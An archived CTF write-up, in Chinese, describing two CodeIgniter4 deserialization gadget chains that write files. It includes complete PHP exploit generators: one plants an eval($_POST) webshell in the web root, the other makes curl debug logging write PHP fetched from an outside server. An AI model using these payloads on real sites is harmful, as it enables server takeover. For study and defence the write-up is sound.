---
title: 巅峰极客 eml管理系统&&一个python题→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/lQXYmp8_4
published_at: '2021-08-25'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
summary: codeIgniter4的两个写文件链子
license: 版权归原作者所有
content_hash: sha256:d666360848218d94637340c9882d7e5d627a4e8aff9d4a3dd1046d2391cbc1b8
---

> **原文标题**：巅峰极客 eml管理系统&&一个python题→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/lQXYmp8_4>
> **发布日期**：2021-08-25 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

蓝帽杯结束了。该公开链子了
也不懂为啥。最近很多人把单独的链子当0day各种*。暂且不谈算不算0day。
链子不应该是配合反序列化漏洞点才算漏洞嘛？？？为啥单独成洞了，没漏洞点能干嘛😅
整的和挖了个框架无条件RCE一样。

# 第一条写文件链子：

触发点，调用任意类的close方法

![](./images/01.webp)

懒得说啥类的close方法。你们慢慢调。
使redis类报错。进入catch调用任意类的error方法

![](./images/02.webp)

接着log方法

![](./images/03.webp)

然后是个抽象方法。找个具体实现方法

```
abstract public function log($level, $message, array $context = []);
```

最后找到

![](./images/04.webp)

前面一堆判断。都可以控制。重点在最后
`$handler`可控，调用setDateFormat。并且参数可控，setDateFormat方法就是返回当前对象。然后调用当前对象的handle方法。说白了。就是调用`$handler`的handle方法

```
$handler = $this->handlers[$className];

if (!$handler->canHandle($level)) {
    continue;
}

if (!$handler->setDateFormat($this->dateFormat)->handle($level, $message)) {
    break;
}
```

最后找到了可写的点，date。当时XCTF有个题。date的注入。。用\转义字符就行。至于fileExtension为php就会添加exit。反正fileExtension都是拼接到文件路径。变个1.php拼接完就成了xxx.1.php。问题不大

![](./images/05.webp)

EXP:

```
<?php
namespace CodeIgniter\Cache\Handlers{
    class RedisHandler{
        protected $redis;
        public function __construct($redis){
            $this->redis=$redis;
        }
    }
}
namespace CodeIgniter\Log{
	class Logger{
		protected $dateFormat = '\<\?\p\h\p\ \e\v\a\l\(\$\_\P\O\S\T\[\"\g\u\o\k\e\"\]\)\;\?\>';
		protected $loggableLevels = ['error','critical'];
		protected $handlerConfig;
		public function __construct($handlerConfig,$handlers){
			$this->handlerConfig=$handlerConfig;
			$this->handlers=$handlers;

		}
	}
}
namespace CodeIgniter\Log\Handlers{
	class FileHandler{
		protected $path='/var/www/html/';
		protected $filePermissions=0777;
		protected $fileExtension='1/../b.php';
		protected $handles=['error'];
	}
}
namespace CodeIgniter\Session\Handlers{
    class RedisHandler{
        protected $redis;
		protected $logger;
        public function __construct($logger){
            $this->redis=new \Redis();
			$this->logger=$logger;
        }
    }
}
namespace{
	use CodeIgniter\Log\Handlers\FileHandler;
	use CodeIgniter\Log\Logger;
    use CodeIgniter\Session\Handlers\RedisHandler as RedisHandler2;
    use CodeIgniter\Cache\Handlers\RedisHandler as RedisHandler1;
	$FileHandler=new FileHandler();
	$Logger=new Logger(['a'=>'b'],['a'=>$FileHandler]);
    $RedisHandler2=new RedisHandler2($Logger);
    $RedisHandler1=new RedisHandler1($RedisHandler2);
    echo urlencode(serialize($RedisHandler1));
}
```

# 第二条写文件链子：

同样的起点

![](./images/06.webp)

调用任意delete方法。并且参数可控

![](./images/07.webp)

调用reqeust。参数可控

![](./images/08.webp)

具体看send方法

![](./images/09.webp)

设置了URL。并且setCURLOptions的参数可控

![](./images/10.webp)

这里参数可控。其实就是指定了curl的日志为xxx.php。curl访问中的信息都会保存进去

![](./images/11.webp)

EXP:

```
<?php

namespace CodeIgniter\HTTP {
    class CURLRequest{
        protected $config = [
            'timeout'         => 1.0,
            'connect_timeout' => 150,
            'debug'           => "Guoke.php",
            'verify'          => true,
        ];
    }
}

namespace CodeIgniter\Session\Handlers {
    class MemcachedHandler
    {
        public $lockKey = 'http://s.guokeya.top/2.php';
        public $memcached;

        public function __construct($memcached)
        {
            $this->memcached = $memcached;
        }
    }
}

namespace CodeIgniter\Cache\Handlers {
    class RedisHandler
    {
        protected $redis;

        public function __construct($redis)
        {
            $this->redis = $redis;
        }
    }
}

namespace {

    use CodeIgniter\Cache\Handlers\RedisHandler;
    use CodeIgniter\Session\Handlers\MemcachedHandler;
    use CodeIgniter\HTTP\CURLRequest;
    $CURLRequest = new CURLRequest();
    $MemcachedHandler = new MemcachedHandler($CURLRequest);
    $RedisHandler = new RedisHandler($MemcachedHandler);
    echo urlencode(serialize($RedisHandler));
}
?>
```

服务器放2.php

```
<?php
header('Set-Cookie: test=<?php phpinfo();?>');
```

当然还有其他链子。这里就分享两个

下一篇：
[巅峰极客 eml管理系统&&一个python题→](https://guokeya.github.io/post/LHcckATV-/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
